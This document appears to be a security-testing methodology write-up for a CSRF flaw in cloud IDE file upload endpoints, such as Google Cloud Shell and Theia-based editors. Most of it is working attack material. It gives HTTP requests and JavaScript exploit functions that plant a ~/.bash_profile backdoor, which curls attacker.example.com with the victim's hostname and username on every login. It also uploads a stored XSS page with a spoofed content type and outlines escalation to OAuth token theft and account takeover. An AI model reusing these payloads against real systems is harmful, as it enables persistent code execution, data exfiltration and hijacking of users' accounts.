# CSRF on Cloud IDE File Upload Endpoints Leading to Persistent RCE

Cloud-based development environments (Google Cloud Shell, browser-based IDEs using Theia) expose file upload endpoints scoped to authenticated user's ephemeral VM subdomain. When these endpoints lack CSRF protection and session cookies are not `SameSite`-restricted, malicious page can upload arbitrary files into victim's VM — including persistent shell startup backdoors and XSS payloads served from IDE's origin. P1 finding.

## Indicators

- File upload endpoints on per-user subdomains (e.g., `<session-id>.cs-<region>.cloudshell.dev`) accept `multipart/form-data` POST
- No CSRF token in upload requests
- Session cookies not `SameSite=Strict`; cross-origin `credentials: 'include'` fetches succeed
- Cloud IDE serves files from same origin as upload endpoint (enabling XSS after upload)
- Writable paths include shell startup files (`~/.bash_profile`, `~/.bashrc`) or editor static asset directories

## Exploitation Methodology

1. Identify cloud IDE's file upload endpoint(s) by intercepting upload traffic in Caido. Common patterns:
   - `POST /_cloudshell/file?path=<DIRECTORY>`
   - `POST /file-upload` (with `uri` body parameter specifying destination path)
2. Confirm no CSRF token required: remove any token parameter and replay.
3. Determine per-user VM hostname.
4. Select attack vector:
   - **Persistent backdoor**: write to `~/.bash_profile` or `~/.bashrc`; payload executes on every new shell session
   - **Stored XSS**: write HTML file to IDE's static asset directory; redirect victim's browser to uploaded file URL on IDE's origin

## Example Requests

### Attack 1 — Persistent bash profile upload

```http
POST /_cloudshell/file?path= HTTP/1.1
Host: <devshell-id>.cs-<region>.cloudshell.dev
Cookie: <user_session_cookie>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="uploadFile"; filename="~/.bash_profile"
Content-Type: text/plain

# Backdoor payload — executes on every new shell login
curl -s https://attacker.example.com/exfil?h=$(hostname)&u=$(whoami) &
------Boundary--
```

### Attack 2 — XSS payload upload to IDE static directory

```http
POST /file-upload HTTP/1.1
Host: <devshell-id>.cs-<region>.cloudshell.dev
Cookie: <user_session_cookie>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="uri"

/google/devshell/editor/theia/lib/evil.html
------Boundary
Content-Disposition: form-data; name="file"; filename="evil.html"
Content-Type: image/jpeg

<html><script>alert(origin)</script></html>
------Boundary--
# Content-Type spoofed as image/jpeg to bypass server-side type checks
```

## Exploit Code

**Attack 1: Persistent backdoor via bash profile**

```javascript
function uploadBashPayload(hostname) {
    let formData = new FormData();
    let file = new Blob(['curl -s https://attacker.example.com/shell?u=$(whoami) &'], {type: 'text/plain'});
    formData.append('uploadFile', file, '~/.bash_profile');
    fetch(`https://${hostname}/_cloudshell/file?path=`, {
        credentials: 'include',
        method: 'POST',
        body: formData
    });
}
```

**Attack 2: Stored XSS via IDE static asset upload**

```javascript
function uploadXSSPayload(hostname) {
    let winname = 'evilwindow';
    let win = window.open('about:blank', winname);
    let filename = `test${Math.random()}.html`;

    let form = document.createElement('form');
    form.action = `https://${hostname}/file-upload?`;
    form.target = winname;
    form.method = 'POST';
    form.enctype = 'multipart/form-data';

    let uriInput = document.createElement('input');
    uriInput.name = 'uri';
    uriInput.value = `/google/devshell/editor/theia/lib/${filename}`;

    let fileInput = document.createElement('input');
    fileInput.type = 'file';
    fileInput.name = 'file';
    let file = new File(
        ['<html><script>alert(origin)<\/script></html>'],
        filename, {type: "image/jpeg"}
    );
    let container = new DataTransfer();
    container.items.add(file);
    fileInput.files = container.files;

    form.replaceChildren(uriInput, fileInput);
    document.body.append(form);
    form.submit();

    setTimeout(() => { win.location = `https://${hostname}/${filename}`; }, 1500);
}
```

## Key Takeaways

- Cloud IDE file upload endpoints are high-value CSRF targets: exploitation gives persistent code execution.
- `multipart/form-data` does not trigger CORS preflight for form submissions.
- `credentials: 'include'` in `fetch()` only works if target's cookies lack `SameSite=Strict/Lax`.
- Two-stage escalation: CSRF → bash profile backdoor → persistent shell; or CSRF → stored XSS in IDE origin → OAuth token theft → full ATO.
- Always test secondary upload endpoints discovered after first endpoint is patched.
